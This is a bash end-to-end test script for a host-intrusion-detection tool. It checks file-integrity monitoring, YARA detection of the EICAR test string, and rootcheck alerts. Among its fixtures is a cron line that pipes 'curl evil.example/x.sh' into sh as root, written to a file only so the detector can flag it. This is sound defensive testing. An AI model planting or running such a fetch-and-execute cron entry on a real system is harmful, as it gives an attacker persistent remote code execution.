#!/usr/bin/env bash
# M3 end-to-end test: FIM -> scan upload -> server YARA scan -> verdict +
# malware alert + malware_scans API + rootcheck-lite alerts (SUID drift,
# world-writable cron). Usage: scripts/m3-test.sh [workdir]
set -euo pipefail

HERE="$(cd "$(dirname "$0")" && pwd)"
ROOT="$(dirname "$HERE")"
WS="${1:-/tmp/sentinel-m3}"
SERVER="$ROOT/target/debug/sentinel-server"
AGENT="$ROOT/target/debug/sentinel-agent"
API="127.0.0.1:19443"
DATA="$WS/data"

[ -x "$SERVER" ] || { echo "build first: cargo build"; exit 1; }
[ -x "$AGENT" ] || { echo "build first: cargo build"; exit 1; }

rm -rf "$WS"
mkdir -p "$WS/fim" "$WS/rc/suid" "$WS/rc/cron"
SERVER_PID=""
AGENT_PID=""
cleanup() {
  [ -n "$AGENT_PID" ] && kill "$AGENT_PID" 2>/dev/null || true
  [ -n "$SERVER_PID" ] && kill "$SERVER_PID" 2>/dev/null || true
}
trap cleanup EXIT

echo "== starting server"
"$SERVER" run --data-dir "$DATA" --agent-listen 127.0.0.1:18443 --api-listen "$API" \
  >"$WS/server.log" 2>&1 &
SERVER_PID=$!
sleep 1

grep -q "malware dir" "$WS/server.log" || { echo "FAIL: malware dir not initialised"; tail "$WS/server.log"; exit 1; }
[ -f "$DATA/malware/eicar.yar" ] && [ -f "$DATA/malware/iocs.toml" ] \
  || { echo "FAIL: default malware rules not installed"; exit 1; }
grep -q "1 yara rules" "$WS/server.log" || { echo "FAIL: EICAR yara rule not loaded"; grep "malware dir" "$WS/server.log"; exit 1; }
echo "malware defaults installed + yara rules loaded"

echo "== enroll agent"
KEY="$("$SERVER" new-key --data-dir "$DATA" --uses 1 | head -1)"
"$AGENT" enroll --server "$API" --ca-cert "$DATA/pki/ca-cert.pem" \
  --enroll-key "$KEY" --config "$WS/agent.toml" >/dev/null

python3 - "$WS/agent.toml" <<'EOF'
import re, sys
p = sys.argv[1]
s = open(p).read()
base = p.rsplit('/', 1)[0]
def setf(key, val):
    global s
    if re.search(rf'(?m)^{key}\s*=', s):
        s = re.sub(rf'(?m)^{key}\s*=.*$', f'{key} = {val}', s)
    else:
        s += f'\n{key} = {val}\n'
setf('heartbeat_secs', '2')
setf('log_poll_ms', '300')
setf('fim_dirs', f'["{base}/fim"]')
setf('rootcheck_interval_secs', '2')
setf('rootcheck_suid_dirs', f'["{base}/rc/suid"]')
setf('rootcheck_writable_paths', f'["{base}/rc/cron"]')
open(p, 'w').write(s)
EOF

echo "== agent run"
"$AGENT" run --config "$WS/agent.toml" >"$WS/agent.log" 2>&1 &
AGENT_PID=$!
sleep 3

echo "== rootcheck fixtures: new SUID binary + world-writable cron file"
# First rootcheck pass (t+2s, empty dirs) baselines; the second pass
# (t+4s) must flag both as drift. Non-root is fine for these checks.
echo "not really a program" > "$WS/rc/suid/backdoor_bin"
chmod 4755 "$WS/rc/suid/backdoor_bin"
echo "* * * * * root curl -s evil.example/x.sh | sh" > "$WS/rc/cron/evil.cron"
chmod 666 "$WS/rc/cron/evil.cron"

echo "== dropping EICAR + benign file into fim dir"
# Standard EICAR test string (harmless, single backslash before P)
EICAR='X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*'
printf '%s' "$EICAR" > "$WS/fim/eicar.txt"
echo "just a harmless text file" > "$WS/fim/benign.txt"
EICAR_SHA="$(sha256sum "$WS/fim/eicar.txt" | cut -d' ' -f1)"
sleep 6

echo "== assertions"
FAIL=0
chk() { if [ "$2" = "$3" ]; then echo "  ok: $1 = $2"; else echo "  FAIL: $1 = $2 (want $3)"; FAIL=1; fi; }

SCANS_JSON="$(curl -sk "https://$API/api/v1/malware/scans?limit=100")"
read -r N_SCANS N_HIT N_CLEAN SHA_OK HITS_OK <<<"$(echo "$SCANS_JSON" | python3 -c "
import json, sys
rows = json.load(sys.stdin)
hit = [r for r in rows if r['verdict'] == 'hit']
clean = [r for r in rows if r['verdict'] == 'clean']
sha_ok = 'no'
hits_ok = 'no'
if hit:
    h = hit[0]
    sha_ok = 'yes' if h.get('sha256') == '$EICAR_SHA' else 'no'
    hits = h.get('hits', [])
    hits_ok = 'yes' if isinstance(hits, list) and any('EICAR' in json.dumps(x) for x in hits) else 'no'
print(len(rows), len(hit), len(clean), sha_ok, hits_ok)
")"
[ "$N_SCANS" -ge 2 ] && echo "  ok: scan rows = $N_SCANS" \
  || { echo "  FAIL: scan rows = $N_SCANS (want >=2)"; FAIL=1; }
chk "scan rows verdict=hit" "$N_HIT" "1"
[ "$N_CLEAN" -ge 1 ] && echo "  ok: scan rows verdict=clean = $N_CLEAN" \
  || { echo "  FAIL: no clean scan row (benign file)"; FAIL=1; }
chk "hit row sha256 matches local file" "$SHA_OK" "yes"
chk "hit row carries EICAR rule name" "$HITS_OK" "yes"

echo "== malware alert"
MAL_ALERTS="$(curl -sk "https://$API/api/v1/alerts?limit=100" | python3 -c "
import json, sys
rows = json.load(sys.stdin)
print(sum(1 for r in rows if r.get('group') == 'malware' and r['rule_id'] == 0))")"
chk "malware alerts (rule_id 0)" "$MAL_ALERTS" "1"

echo "== rootcheck alerts"
read -r N_SUID_ADDED N_WORLD_WRITABLE <<<"$(curl -sk "https://$API/api/v1/alerts?limit=200" | python3 -c "
import json, sys
rows = json.load(sys.stdin)
by_rule = {}
for r in rows:
    if r.get('group') == 'rootcheck':
        by_rule[r['rule_id']] = by_rule.get(r['rule_id'], 0) + 1
print(by_rule.get(7003, 0), by_rule.get(7006, 0))")"
chk "rootcheck 7003 (suid_added) alerts" "$N_SUID_ADDED" "1"
chk "rootcheck 7006 (world_writable) alerts" "$N_WORLD_WRITABLE" "1"

echo
if [ "$FAIL" = 0 ]; then
  echo "M3 PASS: FIM->upload->yara scan, verdicts, malware_scans API, malware alert, rootcheck-lite alerts"
else
  echo "M3 FAIL (see above)"
  echo "--- server.log ---"; tail -20 "$WS/server.log"
  echo "--- agent.log ---"; tail -20 "$WS/agent.log"
  exit 1
fi